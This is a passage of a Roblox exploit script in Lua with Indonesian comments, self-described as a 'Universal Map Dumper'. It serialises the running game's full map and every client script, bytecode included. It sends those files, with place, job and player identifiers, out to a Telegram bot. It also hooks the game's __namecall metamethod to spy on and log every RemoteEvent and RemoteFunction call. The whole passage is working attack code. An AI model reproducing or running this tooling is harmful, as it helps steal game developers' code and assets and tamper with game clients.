                        "--------------------------------------------------------------------------------",
                        src,
                        "\n"
                    }, "\n")

                    SafeAppend(SCRIPTS_FILE, block)

                    if totalScripts % 5 == 0 then
                        SetStatus("2/3 MENGEKSTRAK SCRIPT (" .. tostring(totalScripts) .. ")...", pathStr)
                        SafeWait()
                    end
                end
            end
        end
    end

    return totalScripts, remoteCount
end

--// 11. Pipeline Utama: Dump Full Map + Ekstrak Script + Kirim ke @BimSakSin_bot
local lastMethod = "CustomXML"
local lastScriptCount = 0
local lastRemoteCount = 0
local isBusy = false
local isWaitingStart = false

local function DispatchAllToTelegram()
    SetStatus("3/3 MENGHUBUNGKAN KE @BimSakSin_bot...", "Mendeteksi Chat ID Telegram Anda...")

    local targetChatId = ResolveNumericChatId()
    if not targetChatId then
        SetStatus(
            "KLIK /START DI @BimSakSin_bot!",
            "Buka Telegram -> @BimSakSin_bot -> Start (Otomatis kirim)"
        )

        if not isWaitingStart then
            isWaitingStart = true
            SafeSpawn(function()
                for _ = 1, 20 do
                    SafeWait(3.5)
                    if not (ScreenGui and ScreenGui.Parent) then
                        break
                    end
                    local detected = ResolveNumericChatId()
                    if detected then
                        isWaitingStart = false
                        DispatchAllToTelegram()
                        return
                    end
                end
                isWaitingStart = false
            end)
        end
        return
    end

    local captionBase = string.format(
        "BimSakSin Universal Map Dumper\nGame: %s\nPlaceId: %s | GameId: %s\nJobId: %s\nPlayer: %s\nMetode: %s\nScripts: %d | Remotes: %d",
        RAW_GAME_NAME,
        tostring(game.PlaceId),
        tostring(game.GameId),
        tostring(game.JobId),
        LocalPlayer.Name,
        lastMethod,
        lastScriptCount,
        lastRemoteCount
    )

    local sentSummary = {}

    if TELEGRAM_CONFIG.SendFullScripts then
        local scrBytes = SafeRead(SCRIPTS_FILE)
        if scrBytes and #scrBytes > 0 then
            SetStatus("3/3 MENGIRIM SCRIPT KE TELEGRAM...", SCRIPTS_FILE)
            local okS, msgS = TelegramSendDocument(
                targetChatId,
                SCRIPTS_FILE,
                scrBytes,
                captionBase .. "\nFile: 100% Uncut Scripts & Remotes"
            )
            table.insert(sentSummary, okS and "Scripts:OK" or ("Scripts:ERR(" .. msgS .. ")"))
            SafeWait(0.8)
        end
    end

    if TELEGRAM_CONFIG.SendRBXLX then
        local rbxlxBytes = SafeRead(RBXLX_FILE)
        if rbxlxBytes and #rbxlxBytes > 0 then
            SetStatus("3/3 MENGIRIM .RBXLX KE TELEGRAM...", RBXLX_FILE)
            local okR, msgR = SendFileToTelegramAutoChunked(
                targetChatId,
                RBXLX_FILE,
                rbxlxBytes,
                captionBase .. "\nFile: Full Map .RBXLX (Buka di Roblox Studio)"
            )
            table.insert(sentSummary, okR and "RBXLX:OK" or ("RBXLX:ERR(" .. msgR .. ")"))
        else
            table.insert(sentSummary, "RBXLX:TidakTerbaca")
        end
    end

    SetStatus(
        "SELESAI -> TG (" .. table.concat(sentSummary, " | ") .. ")",
        "Chat ID: " .. tostring(targetChatId) .. " | " .. RAW_GAME_NAME
    )
end

local function RunFullDumpAndSend()
    if isBusy then
        return
    end
    isBusy = true

    SetStatus("1/3 MEMBUAT .RBXLX...", RAW_GAME_NAME .. " (" .. tostring(game.PlaceId) .. ")")

    local rbxlxReady = false
    lastMethod = "CustomXML"

    if type(saveinstance) == "function" then
        local okNative = pcall(function()
            saveinstance({
                FilePath = BASE_NAME .. "_FullDetail",
                mode = "optimized",
                noscripts = false,
                NilInstances = true,
                RemovePlayerCharacters = true,
                IsolateStarterPlayer = false,
                SaveBytecode = true,
                ReadMe = false
            })
        end)
        if okNative then
            SafeWait(1.0)
            if FileExists(RBXLX_FILE) then
                rbxlxReady = true
                lastMethod = "Delta Native saveinstance"
            end
        end
    end

    if not rbxlxReady then
        local okXml, exportedNodes = ExportCustomRBXLX()
        rbxlxReady = okXml
        lastMethod = "Full XML Serializer (" .. tostring(exportedNodes) .. " nodes)"
    end

    SetStatus("2/3 MENGEKSTRAK SEMUA SCRIPT...", "Membaca 100% kode & kegunaan setiap modul...")
    lastScriptCount, lastRemoteCount = ExportAllUncutScripts(lastMethod)

    DispatchAllToTelegram()
    isBusy = false
end

RedumpBtn.MouseButton1Click:Connect(function()
    SafeSpawn(RunFullDumpAndSend)
end)

ResendBtn.MouseButton1Click:Connect(function()
    if not isBusy then
        SafeSpawn(DispatchAllToTelegram)
    end
end)

GEnv.BimSakSinRedumpToTelegram = RunFullDumpAndSend
GEnv.BimSakSinResendTelegram = DispatchAllToTelegram

RunFullDumpAndSend()

--// 12. Aktifkan Live Remote Spy Universal ke File SPY_FILE
SafeWrite(SPY_FILE, string.format("=== UNIVERSAL LIVE REMOTE SPY (%s | PlaceId: %s) ===\n", RAW_GAME_NAME, tostring(game.PlaceId)))

local NoisyPatterns = { "ping", "heartbeat", "mouse", "look", "camera", "animate", "replicate", "syncpos", "step", "footstep", "tilt", "render" }
local function IsNoisy(name)
    local l = string.lower(tostring(name))
    for _, pat in ipairs(NoisyPatterns) do
        if string.find(l, pat, 1, true) then
            return true
        end
    end
    return false
end

local function SerializeVal(val, d)
    d = d or 0
    local t = typeof(val)
    if t == "string" then return string.format("%q", val)
    elseif t == "number" or t == "boolean" or t == "nil" then return tostring(val)
    elseif t == "Instance" then
        local okF, fn = pcall(function() return val:GetFullName() end)
        return string.format("Instance<%s>(%s)", val.ClassName, okF and fn or val.Name)
    elseif t == "Vector3" then return string.format("Vector3(%.2f, %.2f, %.2f)", val.X, val.Y, val.Z)
    elseif t == "CFrame" then
        local p = val.Position
        return string.format("CFrame(%.2f, %.2f, %.2f)", p.X, p.Y, p.Z)
    elseif t == "table" then
        if d >= 2 then return "{...}" end
        local parts = {}
        local n = 0
        for k, v in pairs(val) do
            n = n + 1
            if n > 10 then table.insert(parts, "...") break end
            table.insert(parts, tostring(k) .. "=" .. SerializeVal(v, d + 1))
        end
        return "{" .. table.concat(parts, ", ") .. "}"
    end
    return tostring(val)
end

pcall(function()
    if type(hookmetamethod) == "function" and type(getnamecallmethod) == "function" then
        local oldNamecall
        oldNamecall = hookmetamethod(game, "__namecall", function(self, ...)
            local method = getnamecallmethod()
            if (method == "FireServer" or method == "InvokeServer") and typeof(self) == "Instance" then
                if (self:IsA("RemoteEvent") or self:IsA("RemoteFunction")) and not IsNoisy(self.Name) then
                    local packed = { ... }
                    SafeSpawn(function()
                        local argsOut = {}
                        for i = 1, #packed do
                            table.insert(argsOut, SerializeVal(packed[i], 0))
                        end
                        local okF, fn = pcall(function() return self:GetFullName() end)
                        SafeAppend(SPY_FILE, string.format("[%s] %s(%s)\n", method, okF and fn or self.Name, table.concat(argsOut, ", ")))
                    end)
                end
            end
            return oldNamecall(self, ...)
        end)
    end
end)
